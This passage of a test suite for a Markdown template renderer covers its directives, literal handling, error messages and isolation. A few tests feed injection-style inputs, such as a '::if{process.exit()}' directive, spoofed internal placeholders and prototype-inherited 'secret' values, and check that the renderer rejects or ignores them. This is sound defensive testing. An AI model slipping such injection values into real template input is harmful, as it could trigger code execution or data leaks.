      "``{{ data.name }}",
      ":insert{:markdown=\"data.section\"}",
      "::if{:condition=\"data.enabled\"}",
      "@./ignored.md",
      "::",
      "``",
      "",
      "@./used.md",
    ].join("\n")

    expect(await renderMarkdownTemplate(template, {
      data: { enabled: true, name: "Acme", section: "Rendered" },
    })).toBe([
      "`{{ data.name }}`",
      "`:insert{:markdown=\"data.section\"}`",
      "",
      "```md",
      "{{ data.name }}",
      ":insert{:markdown=\"data.section\"}",
      "::if{:condition=\"data.enabled\"}",
      "@./ignored.md",
      "::",
      "<policy :audience=\"data.name\">literal</policy>",
      "```",
      "",
      "```",
      "{{ data.name }}",
      ":insert{:markdown=\"data.section\"}",
      "::if{:condition=\"data.enabled\"}",
      "@./ignored.md",
      "::",
      "```",
      "",
      "`{{ data.name }} :insert{:markdown=\"data.section\"} ::if{:condition=\"data.enabled\"} @./ignored.md :: `",
      "",
      "@./used.md",
    ].join("\n"))
  })

  it.each([
    ["fenced", "```md\n::else\n::if{:condition=\"data.missing\"}\n{{ data.missing }}\n```"],
    ["indented", "    ::else\n    ::if{:condition=\"data.missing\"}\n    {{ data.missing }}"],
    ["multiline inline", "``\n::else\n::if{:condition=\"data.missing\"}\n{{ data.missing }}\n``"],
  ])("ignores malformed branches in %s code while validating authored branches", async (_kind, code) => {
    const template = `::if{:condition="data.enabled"}\nSelected\n\n${code}\n\n::else-if{:condition="data.fallback"}\nFallback\n::else\nNeither\n::\n::\n::`
    const selected = await renderMarkdownTemplate(template, { data: { enabled: true } })
    expect(selected).toContain("Selected")
    expect(selected).toContain("::else")
    expect(selected).toContain('::if{:condition="data.missing"}')
    expect(selected).toContain("{{ data.missing }}")
    expect(selected).not.toContain("VITEHUBMARKDOWNTEMPLATE")
    await expect(renderMarkdownTemplate(template, { data: { enabled: false, fallback: true } }))
      .resolves.toBe("Fallback")
    await expect(renderMarkdownTemplate(template, { data: { enabled: false, fallback: false } }))
      .resolves.toBe("Neither")
    await expect(renderMarkdownTemplate(`${code}\n\n::if{:condition="data.enabled"}\nUnclosed`))
      .rejects.toThrow("missing a closing")
  })

  it("isolates protected syntax across concurrent renders and a rejected render", async () => {
    const template = '`{{ data.literal }}`\n\n<policy :name="data.name">\n::if{:condition="data.enabled"}\n:insert{:markdown="data.section"}\n::else\nHidden\n::\n::\n</policy>'
    const results = await Promise.allSettled([
      renderMarkdownTemplate(template, { data: { enabled: true, name: "First", section: "First fragment" } }),
      renderMarkdownTemplate(template, { data: { enabled: true, name: "Missing section" } }),
      renderMarkdownTemplate(template, { data: { enabled: false, name: "Last" } }),
    ])
    expect(results[0]).toEqual({ status: "fulfilled", value: "`{{ data.literal }}`\n\n<policy name=\"First\">\nFirst fragment\n</policy>" })
    expect(results[1].status).toBe("rejected")
    expect(results[2]).toEqual({ status: "fulfilled", value: "`{{ data.literal }}`\n\n<policy name=\"Last\">\nHidden\n</policy>" })
  })

  it("preserves blank lines inside fenced code", async () => {
    await expect(renderMarkdownTemplate("```md\nfirst\n\n\nlast\n```"))
      .resolves.toBe("```md\nfirst\n\n\nlast\n```")
  })

  it("keeps directive syntax literal inside raw HTML elements", async () => {
    const template = "<script>\n::else\n::if{:condition=\"data.missing\"}\n::\n</script>"
    await expect(renderMarkdownTemplate(template)).resolves.toBe(template)
    await expect(renderMarkdownTemplate("<style>\n::else\n</style>")).resolves.toBe("<style>\n::else\n</style>")
  })

  it("does not expose internal placeholders or render handlers", async () => {
    const authored = [
      ":markdown-template-raw{value=\"Injected\"}",
      "%%VITEHUB_MARKDOWN_TEMPLATE_FRAGMENT_0%%",
      ":insert{:markdown=\"data.section\"}",
    ].join("\n")
    const rendered = await renderMarkdownTemplate(authored, { data: { section: "Rendered" } })

    expect(rendered).toContain("markdown-template-raw")
    expect(rendered).toContain("%%VITEHUB_MARKDOWN_TEMPLATE_FRAGMENT_0%%")
    expect(rendered).toContain("Rendered")
    expect(rendered).not.toBe("Injected")
  })

  it("keeps former import syntax literal", async () => {
    const template = "@./missing.md @../policy.md @workspace.policy @https://example.com/policy.md"
    await expect(renderMarkdownTemplate(template)).resolves.toBe(template)
  })

  it("rejects missing, null, and non-scalar values", async () => {
    await expect(renderMarkdownTemplate("{{ data.missing }}")).rejects.toThrow("is not defined")
    await expect(renderMarkdownTemplate("{{ data.value }}", { data: { value: null } })).rejects.toThrow("is not defined")
    await expect(renderMarkdownTemplate("{{ data.value }}", { data: { value: {} } })).rejects.toThrow("scalar value")
    await expect(renderMarkdownTemplate(":insert{:markdown=\"data.missing\"}")).rejects.toThrow('binding "data.missing" is not defined')
    await expect(renderMarkdownTemplate(":insert{:markdown=\"data.value\"}", { data: { value: false } })).rejects.toThrow('Insert markdown prop "data.value" must resolve to a string')
    await expect(renderMarkdownTemplate(':insert{markdown="literal"}')).rejects.toThrow('Use :insert{:markdown="data.summary"}')
    await expect(renderMarkdownTemplate(":insert")).rejects.toThrow('Use :insert{:markdown="data.summary"}')
  })

  it.each(["\n", "\r\n", "\r"])("rejects an unclosed if block with %j line endings", async (ending) => {
    const template = ['::if{:condition="data.enabled"}', "Yes"].join(ending)
    await expect(renderMarkdownTemplate(template)).rejects.toMatchObject({ code: "MARKDOWN_TEMPLATE_R0029" })
  })

  it("rejects unsafe expressions and malformed branch chains", async () => {
    await expect(renderMarkdownTemplate("::if{:value=\"data.name\" eq=\"call()\"}\nYes\n::", {
      data: { name: "call()" },
    })).resolves.toBe("Yes")
    await expect(renderMarkdownTemplate("::if{process.exit()}\nNo\n::"))
      .rejects.toThrow("requires a condition or value prop")
    await expect(renderMarkdownTemplateInternal("::if{:condition=\"data.private.enabled\"}\nNo\n::", {
      data: { private: { enabled: true } },
      validateConditionPath: path => path.startsWith("public."),
    })).rejects.toThrow("Unsafe Markdown template condition")
    await expect(renderMarkdownTemplate("::if{:condition=\"data.enabled\"}\nYes\n::else{condition=\"admin\"}\nNo\n::\n::"))
      .rejects.toThrow("else block does not accept a condition")
    await expect(renderMarkdownTemplate("::if{:condition=\"data.enabled\"}\nYes\n::else\nNo\n::else-if{:condition=\"data.admin\"}\nAdmin\n::\n::\n::"))
      .rejects.toThrow("else-if block cannot follow else")
  })

  it("only traverses own properties", async () => {
    const inherited = Object.create({ secret: "leak" }) as Record<string, unknown>
    inherited.visible = "shown"

    await expect(renderMarkdownTemplate("{{ data.secret }}", { data: inherited })).rejects.toThrow("is not defined")
    await expect(renderMarkdownTemplate("{{ data.visible }}", { data: inherited })).resolves.toBe("shown")
  })
})
